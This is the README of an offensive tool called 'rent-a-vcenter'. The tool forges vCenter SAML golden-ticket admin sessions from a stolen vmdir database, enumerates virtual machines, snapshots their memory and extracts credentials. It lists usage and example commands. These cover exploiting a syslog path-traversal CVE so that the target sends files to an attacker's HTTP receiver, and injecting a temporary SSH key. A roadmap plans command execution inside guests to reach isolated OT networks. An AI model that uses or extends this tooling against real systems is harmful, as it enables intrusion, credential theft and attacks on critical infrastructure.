# rent-a-vCenter

vCenter SAML golden ticket — forge an admin session from a stolen `data.mdb`, enumerate VMs, snapshot memory, and pull credentials.

## Usage

```
python3 rent-a-vcenter.py (--local-path PATH | -t HOST) [options]

source (one required):
  --local-path PATH     data.mdb file, directory, or archive
  -t HOST               SMB target — bare host enumerates all shares,
                        or full UNC path (\\host\share\path)
                        also used as vCenter address for --cve

CVE-2026-59310:
  --cve                 exploit syslog path traversal to pull data.mdb
                        default: target curls files to our HTTP receiver
  --ssh                 use SSH/SCP for file transfer instead of HTTP
  --ssh-key PATH        SSH key for --cve --ssh (auto-detected if omitted)
  --lhost IP            our IP for HTTP receiver (auto-detected if omitted)
  --http-port PORT      HTTP receiver port (random 10000-60000 if omitted)

options:
  -u USER               username for SMB auth / SSO fallback
  -p PASS               password for SMB auth / SSO fallback
  -d DOMAIN             domain for SMB auth / SSO override
  --out DIR             output directory (default: ./loot)
  --timeout SECONDS     snapshot task timeout (default: 600)
  -v                    verbose
```

### Examples

```bash
rent-a-vcenter -t 192.168.1.10                              # SMB, anonymous
rent-a-vcenter -t 192.168.1.10 -u admin -p 'P@ss' -d CORP  # SMB, authenticated
rent-a-vcenter -t 192.168.1.10 --cve                        # CVE via HTTP (default)
rent-a-vcenter -t 192.168.1.10 --cve --http-port 8443       # CVE, specific receiver port
rent-a-vcenter -t 192.168.1.10 --cve --lhost 10.0.0.5       # CVE, explicit attacker IP
rent-a-vcenter -t 192.168.1.10 --cve --ssh                  # CVE via SSH/SCP (fallback)
rent-a-vcenter --local-path /path/to/data.mdb               # local file
```

## Setup

```bash
./install.sh
```

Installs Python dependencies, builds [vmkatz](https://github.com/nikaiw/VMkatz) from source, and drops a `rent-a-vcenter` launcher into `~/.local/bin` so you can run it from anywhere.

Requires Python 3.8+ and Rust/cargo (installer will pull Rust via rustup if missing).

## Notes

- `data.mdb` is the vmdir database — found in vCenter backups or at `/storage/db/vmware-vmdir/data.mdb` on the VCSA
- `--cve` exploits CVE-2026-59310 (syslog path traversal) to pull `data.mdb` and solution user creds directly from the target. HTTP mode is default — the target pushes files to our receiver via curl. `--ssh` injects a temporary SSH key with a 10-minute self-destruct timer as a fallback when HTTP is blocked.
- All VMs are enumerated including powered-off. Powered-off VMs can use existing snapshots.
- Memory file downloads use parallel range requests through vCenter. Falls back to ESXi direct (single-stream) if vCenter proxy fails.
- Tested against vCenter 6.x, 7.x, 8.x (including patched 8.0.3)
- SAML golden ticket path is fully passwordless

## Roadmap

- **Guest Operations Manager (GOM)** — interactive shell to run commands inside VMs via VMware Tools (StartProgramInGuest), upload/download files, without needing network access to the guest OS. Useful for reaching isolated networks like plant/OT segments that the vCenter can manage but the attacker can't route to.
